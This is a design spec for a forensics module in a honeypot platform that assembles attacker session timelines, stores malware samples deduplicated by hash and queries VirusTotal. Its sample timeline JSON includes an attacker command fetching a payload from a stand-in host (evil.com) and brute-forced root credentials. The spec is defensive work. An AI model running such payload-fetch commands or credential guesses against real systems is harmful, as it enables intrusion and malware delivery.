# Attack Replay & Forensics — Design Spec

**Sub-project**: Attack Replay & Forensics
**Date**: 2026-04-12
**Status**: Approved

## Overview

Timeline assembly and forensic artifact management for attacker session analysis. Stitches existing parsed log entries, attacker sessions, and enrichment data into chronological replay timelines. Captures file/malware samples with filesystem storage and optional VirusTotal analysis. No new capture infrastructure — leverages data already collected by the log parser and enrichment pipeline.

Key capabilities:
- Chronological timeline assembly per attacker or per session
- Forensic artifact storage (SHA256-deduplicated filesystem + DB metadata)
- VirusTotal hash lookup for captured files
- Streaming file download endpoint for malware samples
- Frontend integration in AttackerDetailPage

## Data Models

### ForensicArtifactORM

| Field | Type | Description |
|-------|------|-------------|
| id | UUID (PK) | |
| attacker_id | String (nullable) | Associated attacker profile |
| honeypot_id | String | Honeypot that captured the file |
| session_id | String (nullable) | Session during which file was captured |
| sha256 | String (unique) | File hash — dedup key |
| md5 | String | MD5 hash |
| file_name | String | Original filename |
| file_size | Integer | Size in bytes |
| file_type | String | Detected type (PE32, ELF, script, unknown) |
| storage_path | String | Relative path under data/artifacts/ |
| captured_at | DateTime | When file was captured |
| vt_result | JSON String (nullable) | VirusTotal analysis result |

### SessionTimelineEntry (Pydantic response model)

| Field | Type | Description |
|-------|------|-------------|
| timestamp | DateTime | When the event occurred |
| entry_type | String | log / artifact / enrichment / session_start / session_end |
| data | dict | Entry-type-specific fields |

## Forensic Service

`ForensicService(db_session)` in `app/services/forensic_service.py`:

### capture_artifact(honeypot_id, attacker_id, session_id, file_bytes, file_name) -> ForensicArtifactORM

1. Compute SHA256 and MD5 of file_bytes
2. Check if SHA256 already exists in DB — if so, return existing record (dedup)
3. Write file to `data/artifacts/{sha256[:2]}/{sha256}` (2-char prefix directory for filesystem distribution)
4. Detect file_type from magic bytes or extension
5. Create ForensicArtifactORM record
6. If `settings.virustotal_api_key` is set, trigger async VT hash lookup and store result

### get_timeline(attacker_id, session_id=None) -> list[SessionTimelineEntry]

1. Query AttackerSessionORM for the attacker (filter by session_id if provided)
2. For each session: create session_start and session_end entries
3. Query HoneypotLogEntryORM for all log entries matching the attacker IP and relevant honeypots
4. Query ForensicArtifactORM for artifacts matching attacker_id
5. Query AttackerProfileORM for enrichment snapshot (threat score, TTPs, threat intel)
6. Merge all entries, sort by timestamp
7. Return as list[SessionTimelineEntry]

### list_artifacts(attacker_id=None, honeypot_id=None) -> list[ForensicArtifactORM]

Filter and return artifacts.

### get_artifact_content(sha256) -> bytes

Read file from `data/artifacts/{sha256[:2]}/{sha256}`, return bytes.

## Log Collector Integration

In `app/services/log_collector.py`, when a `file_download` or `malware_upload` event is parsed:
- If the parsed entry has a SHA256 hash in details, create a ForensicArtifactORM metadata record via `forensic_service.capture_artifact()`
- Actual file content: attempt to read from the honeypot container's download directory (Cowrie stores at `/cowrie/var/lib/cowrie/downloads/`, Dionaea at `/opt/dionaea/var/lib/dionaea/binaries/`)
- If file content unavailable, create metadata-only record (file_size=0, storage_path="")

## API Endpoints

### Forensics Router (`/api/forensics`)

| Method | Endpoint | Auth | Description |
|--------|----------|------|-------------|
| GET | /forensics/timeline/{attacker_id} | viewer | Full attacker timeline |
| GET | /forensics/timeline/{attacker_id}/{session_id} | viewer | Session-specific timeline |
| GET | /forensics/artifacts | viewer | List artifacts (filter: attacker_id, honeypot_id) |
| GET | /forensics/artifacts/{sha256} | analyst | Artifact metadata |
| GET | /forensics/artifacts/{sha256}/download | analyst | Stream file download |
| POST | /forensics/artifacts/{sha256}/analyze | responder | Trigger VirusTotal hash lookup |

### Timeline Response Example

```json
[
  {"timestamp": "...", "entry_type": "session_start", "data": {"session_id": "s1", "honeypot_id": "cowrie-1", "interaction_depth": "deep"}},
  {"timestamp": "...", "entry_type": "log", "data": {"event_type": "ssh_login_attempt", "details": {"username": "root", "password": "admin", "success": false}}},
  {"timestamp": "...", "entry_type": "log", "data": {"event_type": "ssh_login_attempt", "details": {"username": "root", "password": "toor", "success": true}}},
  {"timestamp": "...", "entry_type": "log", "data": {"event_type": "ssh_command", "details": {"command": "wget http://evil.com/payload.sh"}}},
  {"timestamp": "...", "entry_type": "artifact", "data": {"sha256": "abc...", "file_name": "payload.sh", "file_size": 1234, "file_type": "script"}},
  {"timestamp": "...", "entry_type": "enrichment", "data": {"threat_score": 0.85, "ttps": ["T1110", "T1105"], "is_known_malicious": true}},
  {"timestamp": "...", "entry_type": "session_end", "data": {"session_id": "s1", "duration": 342}}
]
```

## Artifact Storage

Files stored at `data/artifacts/{sha256[:2]}/{sha256}`:
- 2-character prefix subdirectory prevents filesystem issues with too many files in one directory
- SHA256 as filename provides automatic deduplication
- Same malware captured from multiple honeypots → single file, multiple ForensicArtifactORM records pointing to same path

## Frontend Integration

Add to existing AttackerDetailPage:
- New "Timeline" tab: chronological list of SessionTimelineEntry items with visual markers (icons per entry_type, color-coded)
- Add "Artifacts" card: table of captured files with sha256, file_name, file_size, file_type, download link

## File Structure

```
backend/app/
  models/
    forensics.py               # ForensicArtifactORM + schemas
  services/
    forensic_service.py        # ForensicService
    log_collector.py           # (modify) Add artifact capture on file events
  routers/
    forensics.py               # Forensics API
  core/
    config.py                  # (modify) Add artifacts_dir setting
frontend/src/
  pages/
    AttackerDetailPage.tsx     # (modify) Add Timeline tab + Artifacts card
backend/tests/
  test_forensic_service.py
  test_forensics_api.py
```

## Testing Strategy

- Unit tests for ForensicService: capture (with dedup), timeline assembly, artifact listing
- Unit tests for file storage: verify SHA256 path creation, dedup behavior
- Integration tests for API: timeline endpoint, artifact list/download, VT analyze trigger
- Verify timeline chronological ordering across mixed entry types
- Verify artifact dedup: same SHA256 → no duplicate file on disk
